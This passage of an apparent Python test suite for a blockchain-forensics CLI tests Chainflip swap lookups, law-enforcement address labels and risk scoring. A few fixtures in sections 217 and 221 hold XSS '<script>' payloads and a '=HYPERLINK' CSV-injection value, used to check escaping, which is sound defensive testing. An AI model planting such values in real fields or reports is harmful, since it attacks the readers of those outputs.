    "btc_vault": {"state": "COMPLETED", "swapId": "2128500", "srcChain": "Bitcoin", "srcAsset": "BTC", "destChain": "Ethereum", "destAsset": "USDC", "destAddress": "0xd56fb87c1ca6d711242b9e5ccfa379fe10709770", "deposit": {"amount": "9998996", "txRef": "49819c78930498ae45a355175b0ff5270d5563a147a49dfe29105e7659c74fe5"}, "swapEgress": {"amount": "5874757225", "txRef": "0x5bc40fb0bb9a19e4f253722dfbfaf24a3c7896f617755191a581dea9134d71c8"}},
    "dot": {"state": "COMPLETED", "swapId": "1", "srcChain": "Ethereum", "srcAsset": "ETH", "destChain": "Polkadot", "destAsset": "DOT", "destAddress": "5DiCAYLA9A64eEBshNctWGeiNxaSE2qW2qBXiNTxzbSqqbqT", "deposit": {"amount": "100000000000000000"}, "swapEgress": {"amount": "311327384979"}, "depositChannel": {"id": "516265-Ethereum-18", "depositAddress": "0x854b80a7f8854a882c0ee6452e84a433fabb3590", "createdAt": 1703013847119}},
}
L215 = {k: cf212.legs(v) for k, v in CF_ANS.items()}
t215 = {k: tc199.swap_text(v) for k, v in L215.items()}
check("ETH vault swap: 780 USDT → 0.425… ETH on eth, completed",
      t215["eth_vault"].startswith("Chainflip swap: 780 USDT → 0.42520426 ETH to 0x29cf41956fc4d95e9129d3c999ff9e029b73e6e6 on eth, tx 0xeaba3d9df9…")
      and t215["eth_vault"].endswith("(completed)"), t215["eth_vault"])
check("ETH channel deposit to BTC: 5,000 USDT → 0.08550786 BTC, the trace command uses --chain btc",
      t215["eth_chan"].startswith("Chainflip swap: 5000 USDT → 0.08550786 BTC to bc1qpwmujk5huuw6kmcy9mypsthpvyh8w7e5y7rn9m on btc")
      and tc199.follow_command(L215["eth_chan"]["out"][0]) == "chainrecon trace bc1qpwmujk5huuw6kmcy9mypsthpvyh8w7e5y7rn9m --chain btc"
      and L215["eth_chan"]["in"][0]["address"] == CHAN, t215["eth_chan"])
check("Tron USDT in 1e6, BTC vault swap in 1e8 to USDC in 1e6 on eth",
      t215["tron_chan"].startswith("Chainflip swap: 10096.015317 USDT → 0.16968812 BTC")
      and t215["btc_vault"].startswith("Chainflip swap: 0.09998996 BTC → 5874.757225 USDC to 0xd56fb87c1ca6d711242b9e5ccfa379fe10709770 on eth"),
      str((t215["tron_chan"], t215["btc_vault"])))
check("Polkadot leg: DOT in 1e10, named, not read by ChainRecon, no trace command",
      "31.1327385 DOT to 5DiCAYLA9A64eEBshNctWGeiNxaSE2qW2qBXiNTxzbSqqbqT on Polkadot (not read by ChainRecon)" in t215["dot"]
      and tc199.follow_command(L215["dot"]["out"][0]) is None, t215["dot"])
unk215 = cf212.legs({**CF_ANS["eth_vault"], "destChain": "Newchain", "destAsset": "NEW"})
check("an unknown chain and asset keep the raw amount and say the units are unknown",
      "425204263782313004 (units unknown) NEW to" in tc199.swap_text(unk215) and "on Newchain (not read by ChainRecon)" in tc199.swap_text(unk215),
      tc199.swap_text(unk215))
ref215 = cf212.legs({**CF_ANS["eth_vault"], "swapEgress": None, "refundEgress": {"amount": "779000000", "txRef": "0x" + "88" * 32},
                     "fillOrKillParams": {"refundAddress": EVM_ME}})
check("a refund goes back to the refund address and says so",
      ref215["status"] == "refund" and tc199.swap_text(ref215).startswith(f"Chainflip swap refunded: 780 USDT back to {EVM_ME}"),
      tc199.swap_text(ref215))
fail215 = cf212.legs({**CF_ANS["eth_vault"], "state": "FAILED", "swapEgress": None, "depositFailure": {"reason": "x" * 500}})
pend215 = cf212.legs({**CF_ANS["eth_vault"], "state": "SWAPPING", "swapEgress": None})
check("a failed swap says failed with its reason cut to 200 characters; a swapping one is pending with no payout",
      fail215["status"] == "failed" and len(fail215["reason"]) == 200 and "failed" in tc199.swap_text(fail215)
      and pend215["status"] == "pending" and "no payout yet (pending" in tc199.swap_text(pend215), tc199.swap_text(fail215))
check("decimals: the table names BSC USDT and Arbitrum ETH as checked live", cf212.DECIMALS[("Bsc", "USDT")] == 18
      and cf212.DECIMALS[("Arbitrum", "ETH")] == 18 and cf212.DECIMALS[("Solana", "SOL")] == 9)
tr215 = cf212.trimmed(CF_ANS["eth_chan"])
check("what is stored drops durations and brokers' accounts", "estimatedDurationsSeconds" not in tr215 and "brokers" not in tr215
      and tr215["depositChannel"]["depositAddress"] == CHAN)

section("216. Chainflip store v18: upgrade from v17 keeps old data, finished swaps answer without a request, --offline reads only the store, pending not stored (add-chainflip-swaps 2.3)")
import sqlite3 as sqlite216
tmp216 = Path198(tempfile.mkdtemp(prefix="cr216-")) / "transfers.sqlite"
c216 = sqlite216.connect(tmp216)
c216.executescript("CREATE TABLE fetched (chain TEXT, address TEXT, asset TEXT, fetched_at INTEGER, PRIMARY KEY (chain,address,asset));"
                   "INSERT INTO fetched VALUES ('btc','bc1qold','',123),('eth','0xold','',456);"
                   "CREATE TABLE thorchain_swaps (txid TEXT PRIMARY KEY, status TEXT, fetched_at INTEGER, payload TEXT, protocol TEXT NOT NULL DEFAULT 'thorchain') WITHOUT ROWID;"
                   "INSERT INTO thorchain_swaps VALUES ('ABC','success',1,'[]','thorchain'); PRAGMA user_version=17;")
c216.commit(); c216.close()
saved216 = store200.DB_PATH
try:
    store200.DB_PATH = tmp216
    c216 = store200._conn()
    ver216 = c216.execute("PRAGMA user_version").fetchone()[0]
    tabs216 = {r[0] for r in c216.execute("SELECT name FROM sqlite_master WHERE type='table'")}
    f216 = dict(c216.execute("SELECT chain, fetched_at FROM fetched").fetchall())
    old216 = c216.execute("SELECT status FROM thorchain_swaps WHERE txid='ABC'").fetchone()
    c216.close()
    check("v17 → v18: chainflip_swaps exists, THORChain rows kept, Bitcoin histories made stale (only Bitcoin)",
          ver216 >= 18 and "chainflip_swaps" in tabs216 and old216 == ("success",) and f216.get("btc", 0) == 0 and f216.get("eth") == 456, str((ver216, f216)))
finally:
    store200.DB_PATH = saved216
REQ216 = []
saved216b = cff212.swap
chains.OFFLINE = chains.FORCE_FRESH = False
try:
    cff212.swap = lambda ident: REQ216.append(ident) or {
        ("0x" + "72" * 32): CF_ANS["eth_chan"], ("0x" + "73" * 32): {**CF_ANS["eth_vault"], "state": "SENDING"}}.get(ident)
    c216 = store200._conn(); c216.execute("DELETE FROM chainflip_swaps"); c216.commit(); c216.close()
    tc199.reset()
    a216 = cf212.lookup("0x" + "72" * 32, "eth")
    b216 = cf212.lookup("0x" + "72" * 32, "eth")
    check("a finished swap is stored and the second lookup makes no request",
          a216["status"] == "found" and b216["reason"] == "stored" and REQ216 == ["0x" + "72" * 32]
          and tc199.swap_text(b216["swaps"][0]) == tc199.swap_text(a216["swaps"][0]), str(REQ216))
    check("it is also stored under the deposit hash the answer names",
          store200.chainflip_get("0x7210d095dc5fc9909dc91251d710c839cf6a6d24ff33bd39b897ef8f3c85faef") is not None)
    cf212.lookup("0x" + "73" * 32, "eth")
    check("a pending swap is not stored", store200.chainflip_get("0x" + "73" * 32) is None)
    REQ216.clear()
    chains.OFFLINE = True
    o216 = cf212.lookup("0x" + "72" * 32, "eth")
    n216 = cf212.lookup("0x" + "74" * 32, "eth")
    check("--offline: a stored swap is shown, an unknown one says offline, no request",
          o216["status"] == "found" and n216["reason"] == "offline" and REQ216 == [])
    chains.OFFLINE = False
    chains.FORCE_FRESH = True
    cf212.lookup("0x" + "72" * 32, "eth")
    check("--fresh asks again", REQ216 == ["0x" + "72" * 32])
finally:
    cff212.swap, chains.OFFLINE, chains.FORCE_FRESH = saved216b, False, False
    tc199.reset()

section("217. Chainflip in trace, report, crosschain and the chainflip command: Vault and channel deposits looked up by hash, payouts said without a request, links without label or risk (add-chainflip-swaps 3.1, 3.2)")
CF_IN = "0x" + "72" * 32
ROWS217 = {"eth": [{"from": EVM_ME, "to": CHAN, "value": 5000.0, "timestamp": 1_950, "hash": CF_IN, "symbol": "ETH"},
                   {"from": CHAN, "to": CF_ETH, "value": 5000.0, "timestamp": 2_000, "hash": "0x" + "a6" * 32, "symbol": "ETH"},
                   {"from": EVM_ME, "to": CF_ETH, "value": 0.5, "timestamp": 1_960, "hash": "0x" + "7a" * 32, "symbol": "ETH"},
                   {"from": EVM_ME, "to": OTHER213, "value": 1.0, "timestamp": 1_970, "hash": "0x" + "7b" * 32, "symbol": "ETH"}],
           "btc": [{"from": CF_BTC_VAULT, "to": BTC_ME, "value": 0.08550786, "timestamp": 3_000, "hash": "40" * 32, "symbol": "BTC"},
                   {"from": CF_DEP_ADDR, "to": BTC_ME, "value": 0.001, "timestamp": 3_000, "hash": "40" * 32, "symbol": "BTC"}]}


def hist217(addr, chain="eth", limit=1000, asset=None, **kw):
    if asset:
        return []
    return [r for r in ROWS217.get(chain, []) if addr in (r["from"], r["to"])]


REQ217 = []
CF_ANS["eth_vault2"] = {**CF_ANS["eth_vault"], "deposit": {"amount": "500000000000000000", "txRef": "0x" + "7a" * 32},
                        "srcAsset": "ETH", "destAsset": "USDT", "destAddress": "0x" + "5c" * 20,
                        "swapEgress": {"amount": "900000000", "txRef": "0x" + "7c" * 32}}
ANS217 = {CF_IN: CF_ANS["eth_chan"], "0x" + "7a" * 32: CF_ANS["eth_vault2"], "2126115": CF_ANS["eth_chan"],
          "15781253-Ethereum-49488": CF_ANS["eth_chan"]}
saved217 = (chains.transfers, prices.native_price, cff212.swap)


def clear217():
    c = store200._conn(); c.execute("DELETE FROM chainflip_swaps"); c.commit(); c.close()
    REQ217.clear(); tc199.reset()
    chains.OFFLINE = chains.FORCE_FRESH = False      # a CLI run with --offline leaves it set


try:
    chains.transfers, prices.native_price = hist217, (lambda c="eth": None)
    cff212.swap = lambda ident: REQ217.append(ident) or ANS217.get(ident)
    clear217()
    tree217, f217 = trace204.build(EVM_ME, "eth", 3, 3)
    con217 = Console204(record=True, width=400)
    con217.print(tree217)
    text217 = " ".join(con217.export_text().split())
    check("a channel deposit (seen through the next hop) shows Chainflip's swap and the command on Bitcoin",
          "Chainflip swap: 5000 USDT → 0.08550786 BTC to bc1qpwmujk5huuw6kmcy9mypsthpvyh8w7e5y7rn9m on btc" in text217
          and "continue there: chainrecon trace bc1qpwmujk5huuw6kmcy9mypsthpvyh8w7e5y7rn9m --chain btc" in text217
          and "Chainflip deposit address — not followed" in text217, text217)
    check("a deposit straight to the Vault is looked up too; the Vault node is not expanded as a generic bridge",
          "Chainflip swap: 0.5 ETH → 900 USDT" in text217 and "Chainflip Vault" in text217 and "crosschain" not in text217, text217)
    check("only the two deposit hashes were sent, not the plain transfer's or any address",
          sorted(REQ217) == sorted([CF_IN, "0x" + "7a" * 32]), str(REQ217))
    links217 = [f for f in f217 if f.get("kind") == "link"]
    check("findings: kind link, method chainflip-status, risk 0, source naming the host, no label on the addresses",
          len(links217) == 2 and all(f["method"] == "chainflip-status" and f["risk"] == 0 and f["protocol"] == "chainflip"
                                     and f["source"] == "Chainflip's own record of the swap, read from its status API (chainflip-swap.chainflip.io)"
                                     for f in links217) and labels199.lookup(CHAN) is None, str(links217)[:300])
    clear217()
    tsh217, _ = trace204.build(EVM_ME, "eth", 1, 3)
    check("at the depth limit the channel's history is not read: no channel lookup",
          CF_IN not in REQ217 and "0x" + "7a" * 32 in REQ217, str(REQ217))
    clear217()
    treein217, fin217 = trace204.build(BTC_ME, "btc", 2, 3, direction="in")
    conin217 = Console204(record=True, width=400)
    conin217.print(treein217)
    textin217 = " ".join(conin217.export_text().split())
    check("--direction in on Bitcoin: the vault's payout is said as one-sided, the swept deposit address not followed, nothing sent",
          "Chainflip payout — the source swap cannot be looked up by payout hash" in textin217
          and "swept together with the Chainflip vault's payout — not followed" in textin217 and REQ217 == [], textin217)
    check("the payout finding is a link with no request and no risk",
          any(f.get("method") == "chainflip-status" and f["direction"] == "payout" and f["looked_up"] == "none" for f in fin217))
    clear217()
    d217, raw217, dig217 = report204.build(EVM_ME, "eth", 3, 3)
    html217 = report204.render_html(d217, raw217, dig217, "x.json")
    check("report: both swaps in cross_chain_links, the HTML names Chainflip's record and the trace command",
          len(d217["cross_chain_links"]) == 2 and "Chainflip swap: 5000 USDT" in html217
          and "chainrecon trace bc1qpwmujk5huuw6kmcy9mypsthpvyh8w7e5y7rn9m --chain btc" in html217 and "Chainflip" in report204._LINKS_INTRO)
    clear217()
    g217 = inv204.build_guidance(inv204.analyse(EVM_ME, "eth", None, 3, 3))
    check("investigate says the funds were swapped through Chainflip", "swapped through Chainflip to another blockchain" in g217["headline"],
          g217["headline"])
    clear217()
    cc217 = " ".join(Runner205().invoke(cli205.app, ["crosschain", EVM_ME, "--chain", "eth"]).output.split())
    check("crosschain lists the Vault deposit's Chainflip swap under the protocol records",
          "Cross-chain swaps" in cc217 and "Chainflip swap: 0.5 ETH → 900 USDT" in cc217 and REQ217 == ["0x" + "7a" * 32], cc217[:500])
    for arg217, want217 in ((CF_IN, "this transaction hash"), ("2126115", "this swap id"), ("15781253-Ethereum-49488", "this deposit channel id")):
        clear217()
        o217 = " ".join(Runner205().invoke(cli205.app, ["chainflip", arg217]).output.split())
        check(f"chainflip {arg217[:20]}: asks about {want217} and shows the swap",
              f"Asking Chainflip's status API (chainflip-swap.chainflip.io) about {want217}" in o217
              and "Chainflip swap: 5000 USDT → 0.08550786 BTC" in o217 and REQ217 == [arg217], o217 + str(REQ217))
    clear217()
    ad217 = Runner205().invoke(cli205.app, ["chainflip", BTC_ME])
    check("chainflip ADDRESS is refused and nothing is sent", ad217.exit_code == 1 and "an address is not accepted" in " ".join(ad217.output.split())
          and REQ217 == [], ad217.output)
    clear217()
    j217 = json198.loads(Runner205().invoke(cli205.app, ["chainflip", "2126115", "--json"]).output)
    check("chainflip --json names the protocol, query kind and source", j217["protocol"] == "chainflip" and j217["query"] == "swap"
          and j217["source"].startswith("Chainflip's own record") and j217["swaps"][0]["swap_id"] == "2126115")
    clear217()
    off217 = " ".join(Runner205().invoke(cli205.app, ["--offline", "chainflip", "2126115"]).output.split())
    check("chainflip --offline asks nothing", REQ217 == [] and "not looked up (offline)" in off217, off217)
    hostile217 = cf212.legs({**CF_ANS["eth_vault"], "destAddress": "<script>alert(1)</script>", "state": "FAILED",
                             "depositFailure": {"reason": "=HYPERLINK(\"http://x\")<script>alert(1)</script>"}})
    fh217 = {**links217[0], "swaps": [hostile217], "looked_up": "found"}
    hh217 = report204.render_html({**d217, "cross_chain_links": [fh217]}, raw217, dig217, "x.json")
    check("hostile Chainflip text is escaped in the case HTML", "<script>alert(1)" not in hh217 and "&lt;script&gt;alert(1)" in hh217)
    check("a Chainflip failure reason starting with = becomes an inert CSV cell; graph edges carry only hashes",
          untrusted206.csv(hostile217["reason"]).startswith("'=")
          and all(set(e.get("chainflip") or []) <= {CF_IN, "0x" + "7a" * 32} for e in trace204.build_graph(EVM_ME, "eth", 3, 3)["edges"]))
    g217b = trace204.build_graph(EVM_ME, "eth", 3, 3)
    check("graph: the channel node is terminal with its note, the edges carry the Chainflip hashes",
          any(n["id"] == CHAN and n["terminal"] and "Chainflip deposit address" in (n.get("note") or "") for n in g217b["nodes"])
          and any(e.get("chainflip") == [CF_IN] for e in g217b["edges"]), str(g217b["nodes"])[:300])
finally:
    chains.transfers, prices.native_price, cff212.swap = saved217
    clear217()
    if not had213:
        cf212._vaults["btc"].discard(CF_BTC_VAULT)



# ---------------------------------------------------------------- add-incident-address-labels
section("218. Law-enforcement address blocks give hacks-le rows: today's 967 FBI addresses, victim/vendor blocks, labels:false and known.json entries give none, the role is cut at ';' (add-incident-address-labels 1.1)")
import copy as copy218
import json as json218
from chainrecon import hacks as hacks218
from pathlib import Path as Path218
hacks218._reset()
le218 = hacks218.le_rows()
by218 = {}
for rows in le218.values():
    for r in rows:
        by218[r["incident"]] = by218.get(r["incident"], 0) + 1
check("today's catalogue gives 967 hacks-le rows: binance 628, bybit 51, harmony 255, stake 33",
      by218 == {"binance-2026": 628, "bybit-2025": 51, "harmony-2022": 255, "stake-2023": 33}, str(by218))
b218 = hacks218.le_rows_for("0xF03AFB1C6A11A7E370920AD42E6EE735DBEDF0B1")
check("a Bybit PSA address gets the scam row with its name, page and official tier, in any case",
      len(b218) == 1 and b218[0]["name"] == "Bybit hack (2025-02-21) — operated by or closely connected to TraderTraitor (FBI)"
      and b218[0]["type"] == "scam" and b218[0]["dataset"] == "hacks-le" and b218[0]["source_kind"] == "official-list"
      and b218[0]["url"] == "https://www.ic3.gov/PSA/2025/PSA250226" and b218[0]["dprk"], str(b218))
h218 = next(r for rows in le218.values() for r in rows if r["incident"] == "harmony-2022")
check("Harmony's name stops at ';', the full role is kept",
      h218["name"].endswith("contained or continue to contain stolen assets (FBI)") and "read as Ethereum" in h218["role"],
      h218["name"])
check("known.json incident entries (Ronin, Coldcard) give no row",
      not hacks218.le_rows_for("0x098B716B8Aaf21512996dC57EB0615e2383E2f96")
      and not hacks218.le_rows_for("bc1qq85v2c926eg6pgxhwp6q7lf6cnsz80qs3fcu9r"))
G218 = {"id": "x-2024", "name": "X", "date": "2024-05", "victim": {"name": "X", "kind": "exchange"},
        "chains": ["eth"], "how": "Funds were taken.", "checked": "2026-11-27",
        "attribution": {"actor": "Someone", "by": "Court", "url": "https://court.example/j"},
        "sources": [{"title": "Court: judgment", "url": "https://court.example/j", "kind": "court"},
                    {"title": "X: statement", "url": "https://x.example/s", "kind": "victim"},
                    {"title": "Police: notice", "url": "https://police.example/n", "kind": "law-enforcement"}],
        "addresses": [{"source": "https://court.example/j", "role": "held funds", "eth": ["0x" + "a1" * 20]},
                      {"source": "https://x.example/s", "role": "our hot wallet", "eth": ["0x" + "a2" * 20]},
                      {"source": "https://police.example/n", "role": "victims", "labels": False, "eth": ["0x" + "a3" * 20]}]}
dir218 = Path218(tempfile.mkdtemp())
(dir218 / "hacks.json").write_text(json218.dumps([G218]))
old218 = hacks218.PATH
hacks218.PATH = dir218 / "hacks.json"; hacks218._reset()
try:
    f218 = hacks218.le_rows()
    check("a court block labels; a victim block and a labels:false block do not",
          set(f218) == {"0x" + "a1" * 20}, str(sorted(f218)))
    check("a non-DPRK attribution gives no dprk flag; the basis names the source's own label",
          not f218["0x" + "a1" * 20][0]["dprk"] and f218["0x" + "a1" * 20][0]["basis"] == "Court: X (held funds)",
          str(f218))
    check("the labels:false block is still cited as context",
          any(r["address"] == "0x" + "a3" * 20 for r in hacks218.addresses("x-2024")["cited"]))
    bad218 = copy218.deepcopy(G218); bad218["addresses"][0]["labels"] = "no"
    try:
        hacks218.validate([bad218], curated_ids=set()); e218 = None
    except hacks218.CatalogueError as e:
        e218 = (e.rec_id, e.field)
    check("a block's labels field must be true or false", e218 == ("x-2024", "addresses"), str(e218))
finally:
    hacks218.PATH = old218; hacks218._reset()


section("219. hacks-le rows in label lookups: a Bybit PSA address is labelled, an OFAC row and known.json win, a hidden row unlabels it, no labels database needed (add-incident-address-labels 1.2)")
from chainrecon.labels import bulk as bulk219, labels as labels219
BY219 = "0xf03AfB1c6A11A7E370920ad42e6eE735dBedF0b1"
KN219 = "0x098B716B8Aaf21512996dC57EB0615e2383E2f96"   # Ronin exploiter, in known.json
OF219 = "0x" + "b2" * 20
hacks218._reset(); bulk219._reset()
l219 = labels219.lookup(BY219)
check("a Bybit PSA address is labelled from hacks-le, type scam, the page in the source",
      l219 and l219["dataset"] == "hacks-le" and l219["type"] == "scam" and l219["incident"] == "bybit-2025"
      and "https://www.ic3.gov/PSA/2025/PSA250226" in l219["source"] and "downloaded" not in l219["source"],
      str(l219))
G219 = copy218.deepcopy(G218)
G219["addresses"][0]["eth"] = ["0x" + "a1" * 20, KN219, OF219]
dir219 = Path218(tempfile.mkdtemp())
(dir219 / "hacks.json").write_text(json218.dumps([G219]))
hacks218.PATH = dir219 / "hacks.json"; hacks218._reset()
saved_db219 = bulk219._db
try:
    bulk219.replace_dataset({"dataset": "ofac-0xb10c", "title": "OFAC", "source": "0xB10C",
                             "source_kind": "official-list", "url": "", "licence": "MIT", "imported_at": "2026-11-28"},
                            [{"key": OF219, "chain": "eth", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "sanctioned", "upstream": "OFAC", "licence": "MIT",
                              "imported_at": "2026-11-28", "lastmod": "", "confidence": "authority_data",
                              "strength": 3, "kind": "attribution", "actor": ""}])
    bulk219._reset()
    check("an OFAC row on the same address is the shown label; the hacks-le row is still there",
          labels219.lookup(OF219)["dataset"] == "ofac-0xb10c"
          and "hacks-le" in {r["dataset"] for r in bulk219.imported_rows(OF219)})
    check("known.json wins over hacks-le", labels219.lookup(KN219).get("dataset") != "hacks-le"
          and "hacks-le" in {r["dataset"] for r in bulk219.imported_rows(KN219)}, str(labels219.lookup(KN219)))
    A219 = "0x" + "a1" * 20
    check("a court-cited fixture address is labelled", labels219.lookup(A219)["dataset"] == "hacks-le")
    bulk219.hide(A219, "hacks-le", "test")
    check("hidden on this machine: unlabelled again, the row marked hidden",
          labels219.lookup(A219) is None and bulk219.imported_rows(A219)[0]["hidden"])
    bulk219.unhide(A219)
    bulk219._db = lambda: None
    check("without a labels database the built-in row still labels", labels219.lookup(A219)["dataset"] == "hacks-le")
finally:
    bulk219._db = saved_db219
    bulk219.drop_dataset("ofac-0xb10c"); bulk219._reset()
    hacks218.PATH = old218; hacks218._reset()


section("220. hacks-le risk: a Bybit PSA address scores 100 with dprk and hack whatever label is shown, a hidden row gives nothing, a non-DPRK attribution gives hack only, a small payment to it is never cut (add-incident-address-labels 2.1)")
from chainrecon import assess as assess220
hacks218._reset(); bulk219._reset()
c220 = labels219.risk_categories(BY219)
check("a Bybit PSA address: dprk and hack from hacks-le, basis naming the PSA, score 100",
      [(e["category"], e["dataset"]) for e in c220] == [("dprk", "hacks-le"), ("hack", "hacks-le")]
      and "FBI/IC3 PSA I-022625-PSA" in c220[0]["basis"] and labels219.risk_score(BY219) == 100, str(c220))
labels219._load()
saved220 = labels219._KNOWN.get(BY219.lower())
labels219._KNOWN[BY219.lower()] = {"name": "Curated exchange", "type": "exchange", "source": "fixture",
                                   "source_kind": "research"}
try:
    k220 = labels219.lookup(BY219)
    check("under a curated exchange label the type stays exchange and dprk and hack stay",
          k220["type"] == "exchange" and {"dprk", "hack"} <= {e["category"] for e in k220["risk_categories"]},
          str(k220))
finally:
    labels219._KNOWN.pop(BY219.lower(), None)
    if saved220:
        labels219._KNOWN[BY219.lower()] = saved220
bulk219.hide(BY219, "hacks-le", "test")
try:
    check("hidden on this machine: no category from hacks-le",
          not [e for e in labels219.risk_categories(BY219) if e["dataset"] == "hacks-le"])
finally:
    bulk219.unhide(BY219)
hacks218.PATH = dir218 / "hacks.json"; hacks218._reset()
try:
    check("a non-DPRK attribution gives hack only",
          [e["category"] for e in labels219.risk_categories("0x" + "a1" * 20)] == ["hack"])
finally:
    hacks218.PATH = old218; hacks218._reset()
ME220 = "0x" + "c3" * 20
rows220 = [{"from": ME220, "to": "0x" + f"{i:040x}", "value": 10.0 + i, "timestamp": i, "hash": f"h{i}"}
           for i in range(1, 40)] + [{"from": ME220, "to": BY219, "value": 0.0001, "timestamp": 99, "hash": "h99"}]
sig220 = [x for x in assess220.exposure_signals(ME220, rows220, 3) if "DPRK" in x.name]
check("a 0.0001 ETH payment to a Bybit PSA address, 40th by value, gives 'sent to DPRK-attributed' with the PSA basis",
      len(sig220) == 1 and sig220[0].name == "sent to DPRK-attributed" and BY219 in sig220[0].observed
      and "FBI/IC3 PSA I-022625-PSA" in sig220[0].observed, str([(x.name, x.observed) for x in sig220]))


section("221. Outputs say which citations label: labels why, hacks show (text and JSON), case files; hostile role text inert (add-incident-address-labels 3.1)")
hacks218._reset(); bulk219._reset()
w221 = " ".join(Runner181().invoke(cli181.app, ["labels", "why", BY219], env={"COLUMNS": "250"}).output.split())
check("labels why on a Bybit PSA address: the incident line ends 'labelled (law-enforcement source)', the hacks-le row "
      "is listed with its page",
      "per https://www.ic3.gov/PSA/2025/PSA250226 — labelled (law-enforcement source)" in w221
      and "hacks-le" in w221 and "a law-enforcement or court citation labels the address" in w221, w221[:900])
j221 = json218.loads(Runner181().invoke(cli181.app, ["hacks", "show", "bybit-2025", "--json"]).output)
check("hacks show --json: the 51 PSA rows carry labels true",
      len(j221["addresses"]) == 51 and all(r["labels"] for r in j221["addresses"]), str(j221["addresses"][:1]))
t221 = " ".join(Runner181().invoke(cli181.app, ["hacks", "show", "ronin-2022"], env={"COLUMNS": "250"}).output.split())
check("hacks show: a known.json citation stays 'cited' without labels, the context note is printed",
      "cited · labels" not in t221 and "│ cited " in t221 and "they add no label and no risk" in t221, t221[-600:])
H221 = copy218.deepcopy(G218)
H221["addresses"][0]["role"] = "held <script>alert(1)</script> funds"
(dir218 / "hacks.json").write_text(json218.dumps([H221]))
hacks218.PATH = dir218 / "hacks.json"; hacks218._reset()
try:
    s221 = " ".join(Runner181().invoke(cli181.app, ["hacks", "show", "x-2024"], env={"COLUMNS": "250"}).output.split())
    check("hacks show text: the court block reads 'cited · labels', the victim and labels:false blocks 'cited'",
          s221.count("cited · labels") == 1 and s221.count("│ cited ") >= 2, s221[:1200])
    case178.new("le221")
    case178.add("le221", "0x" + "a1" * 20, "eth", "suspect")
    fd221 = casefile183.collect("le221")
    html221 = casefile183.render_html(fd221, "{}", "0" * 64, "le221-case.json")
    sect221 = html221.split("<h2>Incidents touched</h2>", 1)[-1].split("<h2>", 1)[0]
    check("HTML case file: the tie says labelled, the hostile role is escaped, the note names hacks-le",
          "labelled (law-enforcement source)" in sect221 and "&lt;script&gt;" in sect221 and "<script>alert" not in sect221
          and "hacks-le" in fd221["incidents"]["note"], sect221[:900])
finally:
    hacks218.PATH = old218; hacks218._reset()


# ---------------------------------------------------------------- add-chainflip-vault-swap-addresses
section("222. Chainflip refresh tool: vault-swap transactions by OP_RETURN 0x01, history summary, classifier, vault-swap addresses among a vault's co-inputs, checkpoint and resume (add-chainflip-vault-swap-addresses 1.1, 1.2)")
import refresh_chainflip_vaults as rcv222
V222 = "bc1p" + "v" * 58
Z222 = "bc1p" + "z" * 58
D222 = "bc1p" + "d" * 58
U222 = "bc1q" + "u" * 38


def _tx222(ins, outs, t=1_763_500_000, opret=None):
    vout = [{"scriptpubkey_address": a, "value": v, "scriptpubkey_type": "v1_p2tr", "scriptpubkey": "5120"} for a, v in outs]
    if opret is not None:
        vout.insert(1, {"scriptpubkey_type": "op_return", "scriptpubkey": opret, "value": 0})
    return {"txid": "%064x" % (hash((tuple(ins), tuple(outs), t)) & (2 ** 255)), "status": {"block_time": t},
            "vin": [{"prevout": {"scriptpubkey_address": a, "value": v}} for a, v in ins], "vout": vout}


swap222 = _tx222([(U222, 76_600_000)], [(Z222, 76_596_000), (U222, 3_359)], opret="6a320112d4e2" + "00" * 46)
thor222 = _tx222([(U222, 1_000)], [(Z222, 900)], opret="6a10" + "3d3a4554482e455448" + "00" * 7)
pay222 = _tx222([(V222, 500_000_000), (Z222, 40_000_000)], [(U222, 41_147_093), (V222, 498_000_000)])
check("a vault swap is output 1 OP_RETURN starting with 0x01; a THORChain memo and a payout are not",
      rcv222.is_vault_swap_tx(swap222) and not rcv222.is_vault_swap_tx(thor222) and not rcv222.is_vault_swap_tx(pay222)
      and rcv222.is_vault_swap_tx(_tx222([(U222, 1)], [(Z222, 1)], opret="6a4c50" + "01" + "00" * 79)))
zs222 = rcv222.summarize(Z222, [pay222, thor222, swap222, swap222])
S1_222 = "bc1p" + "s" * 58
vs222 = rcv222.summarize(V222, [pay222, pay222, _tx222([(D222, 9_000), (V222, 1)], [(V222, 9_001)]),
                                _tx222([(D222, 8_000), (V222, 2)], [(V222, 8_002)]),
                                _tx222([(S1_222, 7_000), (V222, 3)], [(V222, 7_003)]),
                                _tx222([("bc1p" + "p" * 58, 12_727_000_000)], [(V222, 12_727_000_000)], t=1_763_400_000)])
check("summary: first/last seen, count, incoming and vault swaps; the vault's co-inputs and first inputs",
      zs222["tx_count"] == 4 and zs222["incoming"] == 3 and zs222["vault_swaps"] == 2 and zs222["co_inputs"] == {V222: 1}
      and vs222["co_inputs"] == {Z222: 2, D222: 2, S1_222: 1} and vs222["first_inputs"] == {"bc1p" + "p" * 58: 12_727_000_000}
      and vs222["first_seen"] < vs222["last_seen"], str((zs222, vs222))[:300])
check("classifier: mostly vault swaps in → vault-swap address; a vault (rotation and sweeps in) stays a vault",
      rcv222.classify(zs222) == "btc-vault-swap" and rcv222.classify(vs222) == "btc-vault"
      and rcv222.classify({"incoming": 0, "vault_swaps": 0}) == "btc-vault")
calls222 = []
hist222 = {Z222: [pay222] + [swap222] * 30, D222: [pay222, swap222]}
real222 = (rcv222._mempool, rcv222.CKPT)
rcv222.CKPT = Path198(tempfile.mkdtemp()) / ".chainflip_vaults.partial.json"
rcv222._ckpt.clear()


def _fake222(path):
    calls222.append(path)
    a = path.split("/")[1]
    if path.count("/") == 1:
        return {"chain_stats": {"tx_count": len(hist222[a])}}
    return [] if path.count("/") > 3 else hist222[a]


rcv222._mempool = _fake222
try:
    found222 = rcv222.vault_swap_addresses(V222, vs222)
    n222 = len(calls222)
    again222 = rcv222.vault_swap_addresses(V222, vs222)
    rcv222._ckpt.clear()
    rcv222._ckpt_load()
finally:
    rcv222._mempool, ckpt222 = real222[0], rcv222.CKPT
    rcv222.CKPT = real222[1]
check("vault-swap addresses: the 31-transaction co-input is one, named with its vault; a 2-transaction one is skipped after one stats request; one swept with the vault once is never asked about",
      [e["address"] for e in found222] == [Z222] and found222[0]["kind"] == "btc-vault-swap" and found222[0]["vault"] == V222
      and found222[0]["tx_count"] == 31 and f"address/{D222}/txs/chain" not in calls222 and f"address/{D222}" in calls222
      and not any(S1_222 in c for c in calls222), str((found222, calls222))[:300])
check("checkpoint: paged addresses and the stats of skipped ones are kept on disk; a second pass sends nothing; --resume loads it",
      again222 == found222 and len(calls222) == n222 and Z222 in rcv222._ckpt
